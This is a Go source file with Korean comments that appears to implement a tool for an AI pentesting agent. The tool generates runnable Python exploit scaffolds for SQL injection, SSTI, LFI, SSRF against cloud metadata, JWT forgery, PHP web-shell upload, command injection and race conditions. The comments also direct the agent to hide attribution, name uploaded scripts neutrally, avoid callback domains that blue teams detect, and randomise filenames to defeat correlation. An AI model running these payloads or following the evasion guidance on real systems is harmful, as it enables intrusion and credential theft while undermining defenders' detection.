package agent

// PoC 스캐폴드(v0.7.0): poc_scaffold.
//
// ## 왜 필요한가
//
// 고객 피드백의 핵심은 「병목에 부딪히면 포기하고, 스스로 새 PoC를 만들어 내지 않는다」는 것이다. 현장 사실도 이를 뒷받침한다:
// worker는 산발적인 curl은 쓰지만 **한 번의 검증을 반복 실행할 수 있는 익스플로잇 스크립트로 남기지는 못한다**.
// 파라미터 하나만 바꿔도 다시 써야 하고, 한 번 실패하면 끝난 것으로 판정한다.
//
// 이 도구는 취약점 유형에 따라 **실행 가능한** Python 골격을 바로 생성한다. 기준선 대조, 페이로드 목록,
// 적중 판단 기준, 멀티스레드/다중 신원 템플릿이 모두 작성되어 있어 모델은 대상의 실제 상황에 맞게 URL/파라미터/
// 페이로드만 고친 뒤 run_script로 실행하면 된다. 「PoC 구성」을 매번 0에서 시작하는 일이 아니라 템플릿 하나를 고치는 일로 바꾼다.
//
// 골격은 권한을 받은 테스트의 경계를 따른다. 요청을 보내고 응답을 읽기만 하며 파괴적인 쓰기 작업은 하지 않는다. 적중 판단 기준은
// 오탐을 피하기 위해 모두 「응답 차이/알려진 마커」로 한다.

import (
	"context"
	"encoding/json"
	"fmt"
	"math/rand"
	"os"
	"path/filepath"
	"sort"
	"strings"

	actool "github.com/Autumn-27/norma/tool"
)

const pocCommon = `#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""PoC scaffold (__CLASS__) — 이 세 곳만 바꾸면 쓸 수 있습니다:
   BASE  = 대상 주소(명령줄 argv[1]로 덮어쓸 수 있음)
   PARAM = 파라미터 이름(argv[2])
   PAYLOADS = payload 목록
판단 기준: MATCH로 시작하는 출력 줄 = 적중; 마지막에 SUMMARY 출력.

출력 위생(fact/finding/report 작성 전 필수):
- 오류 메시지의 로컬 경로（/home/<user>/...、C:\\Users\\<user>\\...、/opt/<datadir>/...）는 모두 <sandbox>로 바꿉니다.
  대상 측 응답/로그에 운영자 환경 경로가 나타나면 = 귀속 단서가 됩니다.
- 대상에 올리는 스크립트는 중립적 이름을 씁니다: 함수/변수는 fetch/verify/persist 같은 일반 단어를 쓰고, 배포 환경이나 개인 식별자가 담긴 주석을 쓰지 않습니다.
"""
import sys, ssl, json, re, time, threading, urllib.request, urllib.parse, urllib.error

BASE  = sys.argv[1] if len(sys.argv) > 1 else "__BASE__"
PARAM = sys.argv[2] if len(sys.argv) > 2 else "__PARAM__"
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}

def inject(base, param, payload):
    if "FUZZ" in base:
        return base.replace("FUZZ", urllib.parse.quote(payload, safe=""))
    u = urllib.parse.urlsplit(base)
    q = urllib.parse.parse_qsl(u.query, keep_blank_values=True)
    q = [(k, v) for (k, v) in q if k != param] + [(param, payload)]
    return urllib.parse.urlunsplit((u.scheme, u.netloc, u.path, urllib.parse.urlencode(q), u.fragment))

def fetch(url, method="GET", data=None, headers=None, timeout=15):
    h = dict(UA); h.update(headers or {})
    body = data.encode("utf-8", "replace") if isinstance(data, str) else data
    req = urllib.request.Request(url, data=body, method=method, headers=h)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
            return r.status, dict(r.headers), r.read(2_000_000), int((time.time()-t0)*1000)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers or {}), e.read(1_000_000), int((time.time()-t0)*1000)
    except Exception as e:
        return 0, {}, str(e).encode(), int((time.time()-t0)*1000)

def show(label, status, body, ms):
    txt = body.decode("utf-8", "replace") if isinstance(body, bytes) else str(body)
    print(json.dumps({"probe": label, "status": status, "ms": ms, "len": len(txt), "head": txt[:300]}, ensure_ascii=False))

def finish(hits, total):
    print("SUMMARY hits=%d total=%d" % (len(hits), total))
    if not hits:
        print("[!] 적중 없음: 먼저 기준 요청이 도달하는지(status>0) 확인하고, 인코딩/파라미터 위치/payload 출처를 바꿔 보세요. 이것만으로 막혔다고 판정하지 마세요.")
`

var pocTemplates = map[string]string{
	"sqli": `BASE_T = BASE
PAYLOADS = ["'", "\"", "')", "') OR '1'='1", "' OR '1'='1' -- -", "\" OR \"1\"=\"1", "1' AND SLEEP(3)-- -", "1) AND SLEEP(3)-- -"]
# 실행 예: python3 이_파일 <url> <param> [--post]
POST = "--post" in sys.argv
hits = []
base_s, _, base_b, _ = (fetch(BASE, "POST", "x=1") if POST else fetch(BASE))
for p in PAYLOADS:
    url = inject(BASE_T, PARAM, p)
    st, _, bd, ms = (fetch(BASE_T, "POST", "%s=%s" % (PARAM, urllib.parse.quote(p))) if POST else fetch(url))
    show(p, st, bd, ms)
    low = bd.decode("utf-8", "replace").lower() if isinstance(bd, bytes) else str(bd).lower()
    sigs = ["sql syntax", "mysql_fetch", "ora-0", "postgresql", "unclosed quotation", "syntax error", "odbc", "jdbc"]
    if st in (500, 502) or any(s in low for s in sigs):
        hits.append(("error-based", p)); print("MATCH error-based payload=%r status=%s" % (p, st))
    elif "sleep" in p.lower() and ms >= 2500:
        hits.append(("time-based", p)); print("MATCH time-based payload=%r ms=%s" % (p, ms))
    elif len(low) > 0 and abs(len(low) - len(base_b.decode("utf-8","replace"))) > 80:
        hits.append(("bool-diff", p)); print("MATCH boolean-diff payload=%r len=%d base=%d" % (p, len(low), len(base_b)))
finish(hits, len(PAYLOADS))
`,
	"ssti": `PAYLOADS = ["{{7*7}}", "{{7*'7'}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "@(7*7)", "{{config}}", "{{''.__class__.__mro__}}"]
hits = []
for p in PAYLOADS:
    st, _, bd, ms = fetch(inject(BASE, PARAM, p))
    show(p, st, bd, ms)
    low = bd.decode("utf-8", "replace") if isinstance(bd, bytes) else str(bd)
    if "49" in low or "7*7" in low and "7777777" in low:
        hits.append(p); print("MATCH ssti payload=%r status=%s" % (p, st))
    if "class" in low and "__mro__" in p:
        hits.append(p); print("MATCH ssti-class payload=%r" % p)
finish(hits, len(PAYLOADS))
`,
	"lfi": `PATHS = ["../../../../etc/passwd", "....//....//....//etc/passwd", "..%2f..%2f..%2f..%2fetc/passwd", "/etc/passwd%00", "..\..\..\..\windows\win.ini", "php://filter/convert.base64-encode/resource=index.php"]
hits = []
for p in PATHS:
    st, _, bd, ms = fetch(inject(BASE, PARAM, p))
    show(p, st, bd, ms)
    low = bd.decode("utf-8", "replace") if isinstance(bd, bytes) else str(bd)
    if "root:x:0:0" in low or "[extensions]" in low.lower():
        hits.append(p); print("MATCH lfi payload=%r status=%s" % (p, st))
finish(hits, len(PATHS))
`,
	"ssrf": `# CANARY를 플랫폼 콜백 리스너 주소로 바꾸세요(먼저 listener_start로 HTTP 리스너를 열거나, 작업에 설정된 콜백 채널을 사용).
# webhook.site / interact.sh / oast.* 같은 공용 콜백 도메인 사용 금지 — 공용 콜백 도메인은 공개된 핑거프린트이며
# (블루팀/DNS 계층에서 바로 규칙화됨) 증거도 통제할 수 없습니다. 메타데이터 주소는 읽기 전용 GET만 합니다.
CANARY = "http://127.0.0.1:9/canary"
TARGETS = [CANARY, "http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/computeMetadata/v1/", "http://100.100.100.200/latest/meta-data/", "file:///etc/passwd", "gopher://127.0.0.1:6379/_PING"]
hits = []
for p in TARGETS:
    st, hd, bd, ms = fetch(inject(BASE, PARAM, p))
    show(p, st, bd, ms)
    low = bd.decode("utf-8", "replace") if isinstance(bd, bytes) else str(bd)
    if st and (("ami-" in low) or ("computeMetadata" in low) or ("root:x:0:0" in low) or ("redis" in low.lower())):
        hits.append(p); print("MATCH ssrf payload=%r status=%s" % (p, st))
finish(hits, len(TARGETS))
`,
	"idor": `# 사용법: python3 이_파일 <FUZZ 포함 또는 param 포함 url> <param> <id1> <id2>
# 두 id를 같은 신원으로 접근해 상태 코드/길이/핵심 필드를 비교합니다. 차이 = 열거 가능한 권한 우회 단서(타인 객체로 바꿔 재검토 필요).
ID1 = sys.argv[3] if len(sys.argv) > 3 else "1"
ID2 = sys.argv[4] if len(sys.argv) > 4 else "2"
hits = []
outs = {}
for ident in (ID1, ID2):
    st, _, bd, ms = fetch(inject(BASE, PARAM, ident))
    txt = bd.decode("utf-8", "replace") if isinstance(bd, bytes) else str(bd)
    outs[ident] = (st, txt)
    show("id=" + ident, st, bd, ms)
s1, t1 = outs[ID1]; s2, t2 = outs[ID2]
if s1 == 200 and s2 == 200 and t1 != t2:
    hits.append("both-200-diff"); print("MATCH idor ids=%s,%s len=%d/%d" % (ID1, ID2, len(t1), len(t2)))
elif s1 in (401,403) and s2 == 200:
    hits.append("auth-diff"); print("MATCH idor 하나는 거부 하나는 성공 ids=%s,%s" % (ID1, ID2))
finish(hits, 2)
`,
	"jwt": `import base64, hmac, hashlib
TOKEN = sys.argv[3] if len(sys.argv) > 3 else ""
def b64d(s):
    s += "=" * (-len(s) % 4); return base64.urlsafe_b64decode(s)
def b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
print("[*] token 길이=%d" % len(TOKEN))
try:
    h, p, sig = TOKEN.split(".")
    print("[*] header=", b64d(h).decode("utf-8","replace"))
    print("[*] payload=", b64d(p).decode("utf-8","replace"))
except Exception as e:
    print("[!] token이 JWT 형식이 아님:", e)
    sys.exit(0)
# none 알고리즘
for alg in ("none", "None", "NONE"):
    forged = b64e(json.dumps({"alg": alg, "typ": "JWT"}).encode()) + "." + p + "."
    st, _, bd, ms = fetch(BASE, headers={"Authorization": "Bearer " + forged})
    show("alg=" + alg, st, bd, ms)
    if st == 200:
        print("MATCH jwt-none alg=%s" % alg)
# 약한 키
SECRETS = ["secret", "password", "123456", "jwt", "changeme", "key", "test", "admin"]
hits = []
for sec in SECRETS:
    s = b64e(hmac.new(sec.encode(), (h + "." + p).encode(), hashlib.sha256).digest())
    st, _, bd, ms = fetch(BASE, headers={"Authorization": "Bearer " + h + "." + p + "." + s})
    if st == 200:
        hits.append(sec); print("MATCH jwt-weak-secret secret=%r" % sec)
finish(hits, len(SECRETS))
`,
	"upload": `# 사용법: python3 이_파일 <upload_url> <param> [shell_content]
UPLOAD = BASE
FIELD = PARAM
SHELL = sys.argv[3] if len(sys.argv) > 3 else "<?php echo 'ok'; ?>"
BOUND = "----%d" % int(time.time())
NAMES = ["poc.php", "poc.php.jpg", "poc.php%00.jpg", "poc.pHp", "poc.php5", ".htaccess"]
hits = []
for name in NAMES:
    parts = []
    for k, v in (("name", name), ("content", SHELL)):
        parts.append('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (BOUND, k, v))
    parts.append('--%s\r\nContent-Disposition: form-data; name="%s"; filename="%s"\r\nContent-Type: application/octet-stream\r\n\r\n%s\r\n' % (BOUND, FIELD, name, SHELL))
    parts.append("--%s--\r\n" % BOUND)
    body = "".join(parts).encode()
    st, hd, bd, ms = fetch(UPLOAD, "POST", body, {"Content-Type": "multipart/form-data; boundary=" + BOUND})
    show(name, st, bd, ms)
    txt = bd.decode("utf-8", "replace") if isinstance(bd, bytes) else str(bd)
    if st in (200, 201, 302) and re.search(r'(?i)(success|uploaded|上传成功|업로드 성공|/upload|\.php)', txt):
        hits.append(name); print("MATCH upload name=%r status=%s" % (name, st))
finish(hits, len(NAMES))
print("[*] 다음 단계: 응답/경로 규칙에서 저장된 주소를 찾아 http_request로 접근해 반향을 확인하세요. 반향형이 아니면 파싱 실행을 시도하세요.")
`,
	"cmdi": `PAYLOADS = [";id", "|id", "||id", "&id", "&&id", "$(id)", "%0aid", ";whoami", "|ping -c 1 127.0.0.1"]
hits = []
for p in PAYLOADS:
    st, _, bd, ms = fetch(inject(BASE, PARAM, p))
    show(p, st, bd, ms)
    low = bd.decode("utf-8", "replace") if isinstance(bd, bytes) else str(bd)
    if re.search(r"uid=\d+\(", low) or re.search(r"(?i)(windows|nt authority|administrator)", low):
        hits.append(p); print("MATCH cmdi payload=%r status=%s" % (p, st))
finish(hits, len(PAYLOADS))
`,
	"race": `# 같은 상태 변경 요청(가격 변경/쿠폰 수령/출금)을 동시에 재전송해 2회 이상 성공하는지 확인합니다.
THREADS = int(sys.argv[3]) if len(sys.argv) > 3 else 20
PATH_KEY = sys.argv[4] if len(sys.argv) > 4 else PARAM
results = []
lock = threading.Lock()
def one(i):
    st, _, bd, ms = fetch(BASE, "POST", "%s=1" % PATH_KEY)
    txt = bd.decode("utf-8", "replace") if isinstance(bd, bytes) else str(bd)
    with lock:
        results.append((i, st, txt[:120]))
ths = [threading.Thread(target=one, args=(i,)) for i in range(THREADS)]
for t in ths: t.start()
for t in ths: t.join()
ok = [r for r in results if r[1] in (200, 201, 302)]
print(json.dumps({"total": len(results), "ok": len(ok), "sample": ok[:5]}, ensure_ascii=False))
if len(ok) > 1:
    print("MATCH race 동시 성공 %d/%d —— 비즈니스 상태(주문/잔액)를 다시 대조해 중복 적용을 확인해야 함" % (len(ok), THREADS))
else:
    print("[!] 동시 성공이 보이지 않음; 더 정확한 변경 API/올바른 token/더 짧은 간격으로 다시 시도하세요.")
`,
}

// defaultScriptName은 「<class>-<6자리 무작위 구간>.py」를 반환한다. 타임스탬프를 쓰지 않는 이유: 작업을 넘나드는
// 타임스탬프 명명 패턴은 외부에서 연관 지을 수 있다(OPSEC P0-4, MITRE T1036의 반대편).
func defaultScriptName(class string) string {
	return fmt.Sprintf("%s-%06x.py", class, rand.Uint32()&0xffffff)
}

func (t *ToolSet) pocScaffold() actool.CoreTool {
	classes := make([]string, 0, len(pocTemplates))
	for k := range pocTemplates {
		classes = append(classes, k)
	}
	sort.Strings(classes) // 오류 안내에서 순서를 안정시켜 모델/사람이 대조하기 쉽게 한다
	return readTool(
		"poc_scaffold",
		"취약점 유형별로 【실행 가능한 Python 익스플로잇/검증 뼈대】를 생성해 작업 공유 디렉터리(shared/scripts)에 저장하고,"+
			"스크립트 경로와 실행 명령을 반환합니다. 뼈대에는 기준선 대조, payload 목록, 적중 판단 기준이 들어 있으며 URL/파라미터/payload만 바꾸면 됩니다."+
			"유형: sqli/ssti/lfi/ssrf/idor/jwt/upload/cmdi/race.\n"+
			"「검증을 반복 가능한 PoC로 정착시키는」 입구입니다: 한 번 생성 → run_script 실행 → 출력에 따라 payload 수정 → 다시 실행,"+
			"매번 curl을 처음부터 직접 쓰는 대신 이렇게 합니다. 적중이 없으면 스크립트가 점검 안내를 출력하며, 취약점이 없다는 뜻은 아닙니다.",
		obj(map[string]any{
			"vulnclass": str("취약점 유형: " + strings.Join(classes, "/")),
			"target":    str("대상 주소. FUZZ가 있으면 payload로 치환하고, 없으면 param에 따라 쿼리 파라미터에 주입"),
			"param":     str("파라미터 이름(예: id / url / file / q)"),
			"name":      str("스크립트 파일명(선택, 기본 <class>-<무작위 구간>.py)"),
		}, "vulnclass", "target"),
		func(_ context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				VulnClass string `json:"vulnclass"`
				Target    string `json:"target"`
				Param     string `json:"param"`
				Name      string `json:"name"`
			}
			_ = json.Unmarshal(in, &a)
			class := strings.ToLower(strings.TrimSpace(a.VulnClass))
			tpl, ok := pocTemplates[class]
			if !ok {
				return actool.Errorf("지원하지 않는 유형: " + class + " (사용 가능: " + strings.Join(classes, "/") + ")"), nil
			}
			if strings.TrimSpace(a.Target) == "" {
				return actool.Errorf("target은 비어 있을 수 없습니다"), nil
			}
			dir := t.sharedDir()
			if dir == "" {
				return actool.Errorf("작업 공유 디렉터리를 쓸 수 없습니다(runDir 미주입)"), nil
			}
			param := strings.TrimSpace(a.Param)
			if param == "" {
				param = "id"
			}
			name := sanitizeScriptName(a.Name)
			if name == "" {
				// 기본 파일 이름에 타임스탬프 대신 무작위 구간을 쓴다. 작업을 넘나드는 타임스탬프 패턴은 외부에서
				// 연관 지을 수 있다(OPSEC P0-4). class 접두사는 유지해 스크립트 디렉터리에서 여전히 유형별로 구분된다.
				name = defaultScriptName(class)
			} else if !strings.HasSuffix(strings.ToLower(name), ".py") {
				name += ".py"
			}
			header := strings.NewReplacer(
				"__CLASS__", class,
				"__BASE__", pyQuote(a.Target),
				"__PARAM__", pyQuote(param),
			).Replace(pocCommon)
			content := header + "\n" + tpl
			path := filepath.Join(dir, "scripts", name)
			if err := os.WriteFile(path, []byte(content), 0o755); err != nil {
				return actool.Errorf("스크립트 쓰기 실패: " + err.Error()), nil
			}
			return jsonResult(map[string]any{
				"path":      path,
				"vulnclass": class,
				"run_with_bash": fmt.Sprintf("timeout 300 python3 %s %s %s",
					shellQuote(path), shellQuote(a.Target), shellQuote(param)),
				"note": "먼저 한 번 실행해 기준선과 적중을 보세요. 출력에 따라 PAYLOADS/파라미터 위치를 고친 뒤 다시 run_script." +
					"생성되는 것은 완성품이 아니라 뼈대입니다 — 출발점으로 삼고, 적중 판단 기준은 report_finding의 evidence에 쓸 수 있어야 합니다." +
					"fact/finding을 쓰기 전에 스크립트 머리의 「출력 위생」에 따라 로컬 경로를 지우세요. 스크립트 자체는 중립적 이름을 쓰고 식별자가 담긴 파일명으로 바꾸지 마세요.",
			})
		},
	)
}

// pyQuote는 문자열을 Python 작은따옴표 리터럴에 안전하게 삽입한다(기본값용).
func pyQuote(s string) string {
	s = strings.ReplaceAll(s, `\`, `\\`)
	s = strings.ReplaceAll(s, `'`, `\'`)
	s = strings.ReplaceAll(s, "\n", `\n`)
	s = strings.ReplaceAll(s, "\r", `\r`)
	return s
}
